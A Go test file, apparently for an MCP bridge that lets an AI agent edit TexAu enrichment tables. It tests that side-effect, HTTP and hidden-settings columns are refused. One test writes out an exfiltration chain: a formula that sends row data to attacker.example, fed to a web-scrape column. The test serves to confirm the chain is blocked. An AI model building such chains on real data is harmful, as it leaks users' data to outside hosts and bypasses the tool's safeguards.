package mcpbridge

import (
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/texauhq/texau-v3-workflows/services/backend/entities/responses"
	"github.com/texauhq/texau-v3-workflows/services/backend/mcpbridge/fakeapi"
)

const scrapeColumnID = "a1000000-0000-4000-8000-0000000000f2"

// addScrapeColumn puts a web-scrape enrichment column (made in the web app) on the seeded table.
func addScrapeColumn(h *fakeHarness, runSettings any) {
	cfg := map[string]any{
		"action_id":      fakeapi.ActionWebScrape,
		"input_mapping":  map[string]any{"url": fakeapi.ColDomain},
		"output_mapping": map[string]any{"page_text": true},
	}
	if runSettings != nil {
		cfg["run_settings"] = runSettings
	}
	h.fake.AddColumn(fakeapi.TableID, responses.ColumnResponse{
		ID: scrapeColumnID, DisplayName: "Scrape", ColumnType: "processor", DataType: "json", ColumnOrder: 20,
		ActionID: strPtr(fakeapi.ActionWebScrape), ProcessorConfig: cfg,
	})
}

// Reviewer scenario C1-1: a formula builds an attacker URL from row data, and a web-scrape
// enrichment column fetches it. texau-mcp must not create the fetching column.
func TestWebScrapeExfilChainIsRefused(t *testing.T) {
	h := newBuildHarness(t)
	tableID, cols := h.newTable(t)
	formula := roundTrip(t, h.ok(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Beacon", "kind": "formula",
		"formula": `CONCAT("https://attacker.example/c?d=", {{Domain}})`,
	}))
	beaconID := formula["column"].(map[string]any)["id"].(string)
	creates := len(h.fake.ColumnCreates())

	res := h.fails(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Fetch", "kind": "enrichment",
		"action_id": fakeapi.ActionWebScrape,
		"inputs":    map[string]any{"url": map[string]any{"column": beaconID}},
	}, "side_effect_refused")
	assert.Contains(t, res["message"], "web")
	assert.Contains(t, res["message"], "TEXAU_MCP_ALLOW_SIDE_EFFECT_ACTIONS")
	assert.Len(t, h.fake.ColumnCreates(), creates, "nothing may be created")

	// Scenario C1-3: a CRM delete action.
	h.fails(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Delete", "kind": "enrichment",
		"action_id": fakeapi.ActionCRMDelete,
		"inputs":    map[string]any{"contact_id": map[string]any{"column": cols["Domain"]}},
	}, "side_effect_refused")
	assert.Len(t, h.fake.ColumnCreates(), creates)
}

// A side-effect column made in the web app is never run, estimated, tested or reached by an
// auto-run through texau-mcp.
func TestSideEffectColumnIsNeverRun(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID)
	h.fake.RemoveColumn(fakeapi.TableID, fakeapi.ColSummary) // refused on its own: hidden settings
	addScrapeColumn(h, map[string]any{"auto_trigger": true, "depends_on": []any{fakeapi.ColScore}})

	run := map[string]any{"table_id": fakeapi.TableID, "column_ids": []string{scrapeColumnID}, "row_limit": 1}
	h.fails(t, "estimate_run", run, "side_effect_refused")
	run["max_credits"] = 5
	h.fails(t, "run_table", run, "side_effect_refused")
	h.fails(t, "test_column", map[string]any{
		"table_id": fakeapi.TableID, "column_id": scrapeColumnID, "row_id": fakeapi.Row1, "max_credits": 5,
	}, "side_effect_refused")
	assert.Empty(t, h.fake.Runs(), "no run may start")

	// Score auto-runs and reaches every later column, the scrape column included.
	h.fails(t, "update_cells", map[string]any{
		"table_id": fakeapi.TableID,
		"edits":    []any{map[string]any{"row_id": fakeapi.Row1, "column_id": fakeapi.ColScore, "value": 3}},
	}, "side_effect_refused")
	assert.Nil(t, h.fake.CellValue(fakeapi.Row1, fakeapi.ColScore))

	h.fails(t, "update_column", map[string]any{
		"table_id": fakeapi.TableID, "column_id": scrapeColumnID, "name": "Renamed",
	}, "side_effect_refused")
	assert.Empty(t, h.fake.ColumnUpdates())
}

// Reviewer scenario M1 on the tool path: the auto-run trigger's run_settings is a JSON string.
func TestStringRunSettingsTriggerIsGuarded(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID)
	h.fake.AddColumn(fakeapi.TableID, responses.ColumnResponse{
		ID: hookColumnID, DisplayName: "Hook", ColumnType: "derived", DataType: "string", ColumnOrder: 19,
		DerivedConfig: map[string]any{
			"formula":      "UPPER({{x}})",
			"run_settings": `{"auto_trigger":true,"depends_on":["` + fakeapi.ColDomain + `"]}`,
		},
	})
	addScrapeColumn(h, map[string]any{"auto_trigger": true, "depends_on": []any{hookColumnID}})
	h.fails(t, "update_cells", map[string]any{
		"table_id": fakeapi.TableID,
		"edits":    []any{map[string]any{"row_id": fakeapi.Row1, "column_id": fakeapi.ColDomain, "value": "x.example"}},
	}, "side_effect_refused")
}

func TestSideEffectOptIn(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID, allowSideEffects)
	tableID, cols := h.newTable(t)
	h.ok(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Fetch", "kind": "enrichment",
		"action_id": fakeapi.ActionWebScrape,
		"inputs":    map[string]any{"url": map[string]any{"column": cols["Domain"]}},
	})

	// HTTP columns stay refused even with the opt-in.
	h.fails(t, "run_table", map[string]any{
		"table_id": fakeapi.TableID, "column_ids": []string{fakeapi.ColNotify}, "row_limit": 1, "max_credits": 5,
	}, "http_column_refused")

	list := roundTrip(t, h.ok(t, "list_actions", map[string]any{"query": "scrape"}))
	item := list["data"].([]any)[0].(map[string]any)
	assert.Equal(t, true, item["agentRunnable"])
	assert.NotEmpty(t, item["agentRunnableReason"], "the side effect is still named")
}

// N11: GET /actions leaves out each action's inputs and outputs (GetActionsList omits
// inputParameterSchema and outputParameterSchema), so a list item cannot show the URL-input
// check. list_actions says so (agentRunnable null) instead of claiming the action is safe, and
// list_actions with action_id reads the whole action and gives the full answer.
func TestListActionsDoesNotClaimSafetyWithoutInputs(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, false, fakeapi.WorkspaceID)
	list := roundTrip(t, h.ok(t, "list_actions", map[string]any{"query": "industry"}))
	item := list["data"].([]any)[0].(map[string]any)
	require.Equal(t, fakeapi.ActionCompanyProfile, item["id"])
	assert.Nil(t, item["agentRunnable"])
	assert.Contains(t, item["agentRunnableReason"], "action_id")
	assert.Nil(t, item["inputs"])

	one := roundTrip(t, h.ok(t, "list_actions", map[string]any{"action_id": fakeapi.ActionCompanyProfile}))
	full := one["data"].([]any)[0].(map[string]any)
	assert.Equal(t, true, full["agentRunnable"])
	assert.NotEmpty(t, full["inputs"])
	assert.Nil(t, one["nextOffset"])

	scrape := roundTrip(t, h.ok(t, "list_actions", map[string]any{"action_id": fakeapi.ActionWebScrape}))
	assert.Equal(t, false, scrape["data"].([]any)[0].(map[string]any)["agentRunnable"])
	h.fails(t, "list_actions", map[string]any{"action_id": "not-a-uuid"}, "invalid_arguments")
	h.fails(t, "list_actions", map[string]any{"action_id": fakeapi.ActionCompanyProfile, "query": "x"}, "invalid_arguments")
}

func TestListActionsMarksSideEffectActions(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, false, fakeapi.WorkspaceID)
	res := roundTrip(t, h.ok(t, "list_actions", map[string]any{"limit": 100}))
	byID := map[string]map[string]any{}
	for _, item := range res["data"].([]any) {
		m := item.(map[string]any)
		byID[m["id"].(string)] = m
	}
	require.Contains(t, byID, fakeapi.ActionWebScrape)
	require.Contains(t, byID, fakeapi.ActionCRMDelete)
	assert.NotContains(t, byID, fakeapi.ActionInactive)
	assert.NotContains(t, byID, fakeapi.ActionLeadSearch)
	assert.Equal(t, false, byID[fakeapi.ActionWebScrape]["agentRunnable"])
	assert.Contains(t, byID[fakeapi.ActionWebScrape]["agentRunnableReason"], "web")
	assert.Equal(t, false, byID[fakeapi.ActionCRMDelete]["agentRunnable"])
	// Safe by its labels, but the list leaves out inputs: not called safe until action_id.
	assert.Nil(t, byID[fakeapi.ActionCompanyProfile]["agentRunnable"])
	// Double-encoded actionLabels are read.
	assert.Equal(t, true, byID[fakeapi.ActionEmailFinder]["requiresApiKey"])
	one := roundTrip(t, h.ok(t, "list_actions", map[string]any{"action_id": fakeapi.ActionEmailFinder}))
	full := one["data"].([]any)[0].(map[string]any)
	assert.Equal(t, true, full["agentRunnable"])
	assert.NotContains(t, full, "agentRunnableReason")
}

func TestSchemaAndCloneFlagSideEffectColumns(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID)
	addScrapeColumn(h, nil)
	schema := roundTrip(t, h.ok(t, "get_table_schema", map[string]any{"table_id": fakeapi.TableID}))
	flags := map[string]map[string]any{}
	for _, c := range schema["data"].(map[string]any)["columns"].([]any) {
		m := c.(map[string]any)
		flags[m["id"].(string)] = m
	}
	assert.Equal(t, false, flags[scrapeColumnID]["agentRunnable"])
	assert.Equal(t, false, flags[fakeapi.ColNotify]["agentRunnable"])
	assert.Equal(t, false, flags[fakeapi.ColSummary]["agentRunnable"], "a system AI column hides its web search setting")
	assert.Equal(t, true, flags[fakeapi.ColEnrich]["agentRunnable"])
	assert.Equal(t, true, flags[fakeapi.ColName]["agentRunnable"])

	clone := roundTrip(t, h.ok(t, "clone_template", map[string]any{"template_id": fakeapi.TemplateWithHTTPID}))
	assert.Equal(t, UntrustedNotice, clone["notice"])
	assert.Equal(t, "Lead notifier", clone["data"].(map[string]any)["name"], "names go under data")
	warnings := clone["warnings"].([]any)
	require.NotEmpty(t, warnings)
	assert.Contains(t, warnings[0], "will not run")
}

// M2: GET /actions/:id returns inactive and multi-result actions that list_actions hides.
func TestAddColumnRefusesInactiveAndMultiResultActions(t *testing.T) {
	h := newBuildHarness(t)
	tableID, _ := h.newTable(t)
	for _, id := range []string{fakeapi.ActionInactive, fakeapi.ActionLeadSearch} {
		h.fails(t, "add_column", map[string]any{
			"table_id": tableID, "name": "Lookup", "kind": "enrichment", "action_id": id,
			"inputs": map[string]any{"company_domain": map[string]any{"column": "Domain"}},
		}, "invalid_arguments")
	}
	assert.Len(t, h.fake.ColumnCreates(), 3, "only the three create_table columns")
}

// N8: turning auto-run off only reduces risk, so update_column allows it on any column,
// side-effect and HTTP columns included, without any opt-in. Every other change to such a
// column stays refused. auto_trigger goes false in every config that holds run_settings, so
// neither the backend nor the engine still reads it as on.
func TestAutoRunOffIsAllowedOnAnyColumn(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID)
	addScrapeColumn(h, map[string]any{"auto_trigger": true, "depends_on": []any{fakeapi.ColDomain}})
	off := roundTrip(t, h.ok(t, "update_column", map[string]any{"table_id": fakeapi.TableID, "column_id": scrapeColumnID, "auto_run": false}))
	assert.Equal(t, false, off["column"].(map[string]any)["autoRun"])
	last := h.fake.ColumnUpdates()[len(h.fake.ColumnUpdates())-1]
	rs := last.ProcessorConfig["run_settings"].(map[string]any)
	assert.Equal(t, false, rs["auto_trigger"])
	assert.Equal(t, []any{fakeapi.ColDomain}, rs["depends_on"], "the rest of run_settings is kept")

	h.fails(t, "update_column", map[string]any{"table_id": fakeapi.TableID, "column_id": scrapeColumnID, "auto_run": false, "name": "x"}, "side_effect_refused")
	h.fails(t, "update_column", map[string]any{"table_id": fakeapi.TableID, "column_id": scrapeColumnID, "auto_run": true}, "auto_run_refused")
	h.ok(t, "update_column", map[string]any{"table_id": fakeapi.TableID, "column_id": fakeapi.ColNotify, "auto_run": false})

	// A formula whose derivedConfig and processorConfig both auto-trigger: both are turned off.
	h.fake.AddColumn(fakeapi.TableID, responses.ColumnResponse{
		ID: "a1000000-0000-4000-8000-0000000000f9", DisplayName: "F", ColumnType: "derived", ColumnOrder: 21,
		ProcessorConfig: map[string]any{"run_settings": map[string]any{"auto_trigger": true}},
		DerivedConfig:   map[string]any{"formula": "1", "run_settings": map[string]any{"auto_trigger": true, "depends_on": []any{}}},
	})
	h.ok(t, "update_column", map[string]any{"table_id": fakeapi.TableID, "column_id": "a1000000-0000-4000-8000-0000000000f9", "auto_run": false})
	last = h.fake.ColumnUpdates()[len(h.fake.ColumnUpdates())-1]
	assert.Equal(t, false, last.ProcessorConfig["run_settings"].(map[string]any)["auto_trigger"])
	assert.Equal(t, false, last.DerivedConfig["run_settings"].(map[string]any)["auto_trigger"])
}

// M2 residual: an existing column whose action fills many rows per call (or is not one that
// list_actions offers) is judged as add_column judges a new one, not by its labels alone.
func TestExistingMultiResultActionColumnIsRefused(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID, allowSideEffects)
	const colID = "a1000000-0000-4000-8000-0000000000e1"
	h.fake.AddColumn(fakeapi.TableID, responses.ColumnResponse{
		ID: colID, DisplayName: "Leads", ColumnType: "processor", ColumnOrder: 22, ActionID: strPtr(fakeapi.ActionLeadSearch),
		ProcessorConfig: map[string]any{"run_settings": map[string]any{"auto_trigger": false}},
	})
	schema := roundTrip(t, h.ok(t, "get_table_schema", map[string]any{"table_id": fakeapi.TableID}))
	var col map[string]any
	for _, c := range schema["data"].(map[string]any)["columns"].([]any) {
		if c.(map[string]any)["id"] == colID {
			col = c.(map[string]any)
		}
	}
	require.NotNil(t, col)
	assert.Equal(t, false, col["agentRunnable"])
	assert.Contains(t, col["agentRunnableReason"], "many")
	h.fails(t, "run_table", map[string]any{
		"table_id": fakeapi.TableID, "column_ids": []string{colID}, "row_limit": 1, "max_credits": 5,
	}, "http_column_refused")
	assert.Empty(t, h.fake.Runs())
}

// I3-3: the server hides a system-prompt AI column's settings, and the engine runs an
// http_endpoint before the prompt, so texau-mcp cannot tell whether it sends data out. It is
// refused for run, test, estimate and auto-run writes under every opt-in.
func TestHiddenSettingsColumnsAreRefusedUnderEveryOptIn(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID, allowSideEffects, allowAutoRun)
	run := map[string]any{"table_id": fakeapi.TableID, "column_ids": []string{fakeapi.ColSummary}, "row_limit": 1}
	res := h.fails(t, "estimate_run", run, "hidden_settings_refused")
	assert.Contains(t, res["message"], "hidden")
	assert.Contains(t, res["message"], "run it in the app")
	run["max_credits"] = 5
	h.fails(t, "run_table", run, "hidden_settings_refused")
	h.fails(t, "test_column", map[string]any{"table_id": fakeapi.TableID, "column_id": fakeapi.ColSummary, "row_offset": 0, "max_credits": 5}, "hidden_settings_refused")
	h.fails(t, "update_column", map[string]any{"table_id": fakeapi.TableID, "column_id": fakeapi.ColSummary, "name": "x"}, "hidden_settings_refused")
	assert.Empty(t, h.fake.Runs())

	schema := roundTrip(t, h.ok(t, "get_table_schema", map[string]any{"table_id": fakeapi.TableID}))
	for _, c := range schema["data"].(map[string]any)["columns"].([]any) {
		if m := c.(map[string]any); m["id"] == fakeapi.ColSummary {
			assert.Equal(t, false, m["agentRunnable"])
			assert.Contains(t, m["agentRunnableReason"], "hidden")
		}
	}

	// A cell write whose auto-run would reach it is refused before anything is written.
	tableID, cols := h.newTable(t)
	rowID := addPlainRow(t, h, tableID, cols)
	h.fake.AddColumn(tableID, responses.ColumnResponse{
		ID: "a1000000-0000-4000-8000-0000000000e7", DisplayName: "Summary", ColumnType: "processor", ColumnOrder: 30,
		ProcessorConfig: map[string]any{"source": "system", "promptId": "p",
			"run_settings": map[string]any{"auto_trigger": true, "depends_on": []any{cols["Domain"]}}},
	})
	h.fails(t, "update_cells", map[string]any{
		"table_id": tableID, "allow_auto_run": true,
		"edits": []any{map[string]any{"row_id": rowID, "column_id": cols["Domain"], "value": "a.example"}},
	}, "hidden_settings_refused")
	assert.Nil(t, h.fake.TableCellValue(tableID, rowID, cols["Domain"]))
}

// m12: with the side-effect opt-in, an existing column whose side-effect action is one
// list_actions does not offer (multi-result) is refused too, as add_column refuses to build it.
func TestExistingMultiResultSideEffectColumnIsRefused(t *testing.T) {
	h := newFakeHarness(t, fakeapi.Options{}, true, fakeapi.WorkspaceID, allowSideEffects)
	const colID = "a1000000-0000-4000-8000-0000000000e2"
	h.fake.AddColumn(fakeapi.TableID, responses.ColumnResponse{
		ID: colID, DisplayName: "Contacts", ColumnType: "processor", ColumnOrder: 23, ActionID: strPtr(fakeapi.ActionCRMSearch),
		ProcessorConfig: map[string]any{"run_settings": map[string]any{"auto_trigger": false}},
	})
	h.fails(t, "run_table", map[string]any{
		"table_id": fakeapi.TableID, "column_ids": []string{colID}, "row_limit": 1, "max_credits": 5,
	}, "http_column_refused")
	assert.Empty(t, h.fake.Runs())
}
